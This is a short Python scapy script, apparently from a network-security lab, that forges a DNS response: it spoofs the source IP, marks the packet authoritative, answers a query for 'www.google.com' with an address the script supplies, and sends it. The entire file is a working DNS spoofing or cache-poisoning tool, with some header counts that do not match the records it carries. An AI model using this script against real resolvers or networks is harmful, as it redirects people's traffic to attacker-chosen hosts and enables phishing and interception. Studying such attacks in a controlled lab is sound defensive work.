import lab_credentials
from scapy.all import *
import sys
import socket

def is_running_under_pytest():
    return "pytest" in sys.modules

def main():
    if not is_running_under_pytest():
        # Validate and retrieve arguments only if not running under pytest
        if len(sys.argv) < 4:
            print("Error: Missing required arguments.")
            sys.exit(1)

        src = sys.argv[1]
        dst = sys.argv[2]
        dport = int(sys.argv[3])
    else:
        # Provide default values when running under pytest
        src = (lab_credentials.get('ip_1586'))
        dst = (lab_credentials.get('ip_1583'))
        dport = 53
    # Build the DNS query packet
    ip_layer = IP(src=src, dst=dst)
    udp_layer = UDP(sport=53, dport=dport)
    dns_layer = DNS(
        id=12345,
        qd=DNSQR(
            qname='www.google.com',
            qtype='A',
        ),
        aa=1,
        rd=0,
        qr=1,
        qdcount=3,
        ancount=1,
        nscount=0,
        arcount=0,
        ar=DNSRR(
            rrname='www.google.com',
            type='A',
            ttl=600,
            rdata=(lab_credentials.get('ip_0047')))
    )

    dns_response_packet = ip_layer / udp_layer / dns_layer
    dns_response_packet.show()
    send(dns_response_packet)


if __name__ == "__main__":
    main()